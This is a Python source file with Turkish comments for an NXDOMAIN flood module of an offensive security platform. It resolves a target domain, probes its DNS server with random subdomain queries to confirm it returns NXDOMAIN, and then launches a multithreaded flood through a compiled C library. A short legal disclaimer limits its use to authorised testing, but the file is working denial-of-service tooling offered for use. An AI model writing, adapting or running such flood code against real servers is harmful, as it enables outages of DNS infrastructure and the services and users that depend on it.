"""
╔══════════════════════════════════════════════════════════════════╗
║           NXDOMAIN  —  DNS NXDOMAIN Flood Module                 ║
║                                                                  ║
║   Part of the DoZER Offensive Security Platform                  ║
║   Developed by  Netlore Security  <netloresecurity.com>          ║
║   Author  : Netlore Security Research Team                       ║
║   Version : 1.0.0  (Hybrid Python + C)                           ║
║   License : MIT                                                  ║
╚══════════════════════════════════════════════════════════════════╝

YASAL UYARI
-----------
Bu araç yalnızca eğitim ve güvenlik araştırmaları amacıyla yazılmıştır.
Yalnızca kendi kontrolünüzdeki veya açık yazılı izin aldığınız sistemlerde
kullanınız. Yetkisiz sistemlere karşı kullanmak yasadışıdır.

Teknik Arka Plan
----------------
NXDOMAIN flood, DNS sunucusuna var olmayan (random) subdomain sorguları
göndererek sunucunun her biri için cache kontrolü ve authoritative sorgusu
yapmasını sağlar. Unique sorgular cache’i bypass eder; sunucu CPU ve
ağ kaynağı tüketir.

Kullanım
--------
  python nxdomain.py <domain>

  Önce make ile C kütüphanesi derlenmeli (Linux):
    make
    python nxdomain.py example.com

Bağımlılıklar
-------------
  Python 3.7+, standart kütüphane. Flood engine için derlenmiş .so (Linux).
"""

import socket
import struct
import random
import string
import sys
import os
import argparse
import ctypes

DNS_PORT = 53
TIMEOUT_PORT = 3
TIMEOUT_VULN = 2
VULN_QUERIES = 5
VULN_MIN_NXDOMAIN = 3
RCODE_NXDOMAIN = 3
RCODE_REFUSED = 5


def _build_dns_query(fqdn: str, txid: int) -> bytes:
    """Tek bir A kaydı sorgusu için ham DNS paketi oluşturur (RFC 1035)."""
    # Header: ID, flags 0x0100 (RD=1), QDCOUNT=1, AN/NS/AR=0
    header = struct.pack(
        ">HHHHHH",
        txid & 0xFFFF,
        0x0100,
        1,
        0,
        0,
        0,
    )
    # QNAME: her label için 1 byte uzunluk + label, sonunda 0
    qname = b""
    for label in fqdn.split("."):
        if not label:
            continue
        qname += bytes([len(label)]) + label.encode("ascii")
    qname += b"\x00"
    # QTYPE A, QCLASS IN
    qtail = struct.pack(">HH", 1, 1)
    return header + qname + qtail


def _parse_rcode(response: bytes) -> int:
    """DNS yanıt paketinden RCODE değerini döndürür (en az 12 byte gerekir)."""
    if len(response) < 12:
        return -1
    flags = struct.unpack(">H", response[2:4])[0]
    return flags & 0x000F


def _random_subdomain(length: int = 10) -> str:
    """a-z ve 0-9 ile rastgele subdomain etiketi."""
    chars = string.ascii_lowercase + string.digits
    return "".join(random.choices(chars, k=length))


def _resolve_ip(domain: str) -> str:
    """Domain adını IPv4 adresine çözer. Başarısızsa sys.exit(1)."""
    try:
        for res in socket.getaddrinfo(domain, None, socket.AF_INET, socket.SOCK_DGRAM):
            family, _, _, _, sockaddr = res
            if family == socket.AF_INET:
                return sockaddr[0]
    except socket.gaierror:
        pass
    return ""


def _check_dns_port(domain: str) -> bool:
    """
    Hedef domain'in 53 portunda DNS (UDP) yanıt verip vermediğini kontrol eder.
    Bir test sorgusu gönderir; timeout içinde yanıt gelmezse False döner.
    """
    ip = _resolve_ip(domain)
    if not ip:
        return False
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(TIMEOUT_PORT)
    try:
        q = _build_dns_query("test." + domain, random.randint(1, 65535))
        sock.sendto(q, (ip, DNS_PORT))
        data, _ = sock.recvfrom(512)
        return len(data) >= 12
    except (socket.timeout, socket.error, OSError):
        return False
    finally:
        sock.close()


def _check_vulnerability(domain: str) -> bool:
    """
    En az VULN_QUERIES adet rastgele subdomain sorgusu gönderir.
    En az VULN_MIN_NXDOMAIN tanesi NXDOMAIN (RCODE=3) dönerse True.
    REFUSED veya yanıt yoksa False.
    """
    ip = _resolve_ip(domain)
    if not ip:
        return False
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(TIMEOUT_VULN)
    nx_count = 0
    try:
        for _ in range(VULN_QUERIES):
            sub = _random_subdomain(random.randint(8, 12))
            fqdn = f"{sub}.{domain}"
            q = _build_dns_query(fqdn, random.randint(1, 65535))
            try:
                sock.sendto(q, (ip, DNS_PORT))
                data, _ = sock.recvfrom(512)
                rcode = _parse_rcode(data)
                if rcode == RCODE_NXDOMAIN:
                    nx_count += 1
                elif rcode == RCODE_REFUSED:
                    return False
            except (socket.timeout, socket.error, OSError):
                pass
        return nx_count >= VULN_MIN_NXDOMAIN
    finally:
        sock.close()


def _load_flood_lib():
    """nxdomain_flood.so (.dll) kütüphanesini yükler. Bulunamazsa sys.exit(1)."""
    root = os.path.dirname(os.path.abspath(__file__))
    for name in ("nxdomain_flood.so", "nxdomain_flood.dll", "libnxdomain_flood.so"):
        path = os.path.join(root, name)
        if os.path.isfile(path):
            return ctypes.CDLL(path)
    sys.stderr.write("Hata: nxdomain_flood.so bulunamadı. Önce 'make' ile derleyin.\n")
    sys.exit(1)


def _run_flood(domain: str, resolver_ip: str, thread_count: int) -> None:
    """C flood engine'i başlatır; SIGINT/Ctrl+C ile durur."""
    lib = _load_flood_lib()
    lib.start_flood.argtypes = [ctypes.c_char_p, ctypes.c_char_p, ctypes.c_int]
    lib.start_flood.restype = None
    lib.start_flood(domain.encode("ascii"), resolver_ip.encode("ascii"), thread_count)


# ---------------------------------------------------------------------------
# Banner
# ---------------------------------------------------------------------------

_BANNER = r"""
 _   __  __  ___   ___  __  __  ___   _   _ __  __
| \ | \ \/ / / _ \ / _ \|  \/  |/ _ \ | \ | |  \/  |
|  \| |\  / | | | | | | | |\/| | | | |  \| | |\/| |
| |\  |/  \ | |_| | |_| | |  | | |_| | |\  | |  | |
|_| \_/_/\_\_\___/ \___/|_|  |_|\___/|_| \_|_|  |_|

  [ Part of DoZER Offensive Security Platform ]
  [ Developed by Netlore Security             ]
  [ https://netloresecurity.com               ]
"""


def _print_banner() -> None:
    print(_BANNER)


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

def _parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        prog="nxdomain",
        description="NXDOMAIN Flood aracı — yalnızca eğitim ve yetkili pentest amaçlıdır.",
    )
    parser.add_argument(
        "domain",
        metavar="DOMAIN",
        help="Hedef domain (örn. example.com).",
    )
    return parser.parse_args()


def main() -> None:
    args = _parse_args()
    domain = args.domain.strip().rstrip(".")

    if not domain:
        sys.stderr.write("Hata: domain boş olamaz.\n")
        sys.exit(1)

    resolver_ip = _resolve_ip(domain)
    if not resolver_ip:
        sys.stderr.write(f"Hata: '{domain}' çözülemedi (DNS sunucusu bulunamadı).\n")
        sys.exit(1)

    if not _check_dns_port(domain):
        sys.stderr.write(f"Hata: {domain} 53 portunda DNS yanıt vermiyor.\n")
        sys.exit(1)

    if not _check_vulnerability(domain):
        sys.stderr.write("Sunucu NXDOMAIN flood'a etkilenir görünmüyor. Çıkılıyor.\n")
        sys.exit(1)

    _print_banner()
    thread_count = (os.cpu_count() or 4) * 50
    print(f"Hedef: {domain} ({resolver_ip})")
    print(f"Thread: {thread_count}")
    print("Flood başlatıldı. Durdurmak için Ctrl+C.")
    _run_flood(domain, resolver_ip, thread_count)


if __name__ == "__main__":
    main()
